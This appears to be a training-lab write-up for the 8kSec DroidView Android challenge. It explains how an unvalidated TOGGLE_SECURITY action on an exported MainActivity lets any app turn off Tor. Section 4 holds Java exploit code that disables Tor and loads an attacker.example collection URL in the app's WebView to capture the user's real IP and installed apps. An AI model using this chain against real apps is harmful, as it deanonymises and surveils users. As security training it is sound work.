---
title: "DroidView — 8kSec (Tor-toggle logic flaw → deanon + exfil)"
published: 2026-08-05
description: "Inconsistent enforcement of a TOGGLE_SECURITY action (validated on broadcast, unvalidated via onNewIntent) plus an exported MainActivity lets a zero-permission app disable Tor, redirect the WebView and exfiltrate the real IP and installed apps."
tags: [android, 8ksec, mobile-hacking-lab, intent-spoofing, exported-components, logic-flaw, webview]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *DroidView — Ultimate Private Browsing* · `com.eightksec.droidview` · up to Android 15. A "Tor privacy" app broken by inconsistent IPC validation — exploit needs no permission beyond `INTERNET`.
> **Tools:** jadx · Android Studio/ADB.

## 1. Executive summary

DroidView routes browsing through Tor. A malicious app can **silently disable Tor**, **redirect the victim to an attacker URL** inside DroidView's own WebView, and **exfiltrate** the real IP, device fingerprint, and the full installed-app list. Root cause: an **inconsistent security logic flaw** — the `TOGGLE_SECURITY` action is validated when received via `BroadcastReceiver`, but **completely unvalidated** when received via `Activity.onNewIntent()`. Combined with an exported `MainActivity` and a `LOAD_URL` action, it forms a reliable chain.

## 2. Exported components

```xml
<activity android:name="com.eightksec.droidview.MainActivity" android:exported="true">
  <intent-filter><action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="http"/><data android:scheme="https"/></intent-filter>
  <!-- no permission protection -->
  <intent-filter><action android:name="com.eightksec.droidview.LOAD_URL"/></intent-filter>
  <intent-filter><action android:name="com.eightksec.droidview.TOGGLE_SECURITY"/></intent-filter>
</activity>
<service android:name="com.eightksec.droidview.TokenService" android:exported="true">…</service>
```

## 3. The flaw

`TOGGLE_SECURITY` has a validation check **only** on the broadcast path. Delivered straight to the exported `MainActivity` (which routes through `onNewIntent()`), the same action skips validation entirely — so an external app flips Tor off. `LOAD_URL`, also unprotected, then drives the in-app WebView.

## 4. Exploit chain (zero extra permissions)

1. Send `TOGGLE_SECURITY` to the exported `MainActivity` → **Tor disabled** (no validation on this path).
2. Send `LOAD_URL` with an attacker URL → DroidView loads it in its WebView over the **real** connection.
3. The attacker page (or the leaked `TokenService`/fingerprint data) harvests the **real IP**, device fingerprint, and installed-app list → exfiltrate.

```java
startActivity(new Intent("com.eightksec.droidview.TOGGLE_SECURITY")
    .setClassName("com.eightksec.droidview","com.eightksec.droidview.MainActivity"));
startActivity(new Intent("com.eightksec.droidview.LOAD_URL")
    .setClassName("com.eightksec.droidview","com.eightksec.droidview.MainActivity")
    .putExtra("url","https://attacker.example/collect"));
```

## 5. Fix

Enforce the **same** validation on every entry path (broadcast, `onNewIntent`, deep link); make security-sensitive actions non-exported or signature-permission-guarded; never let an external intent toggle a privacy control or drive the WebView to arbitrary URLs.

## Certificate

![8kSec certificate — DroidView, Ahmed Alnajjar](/img/certs/8ksec/cert5-1.png)
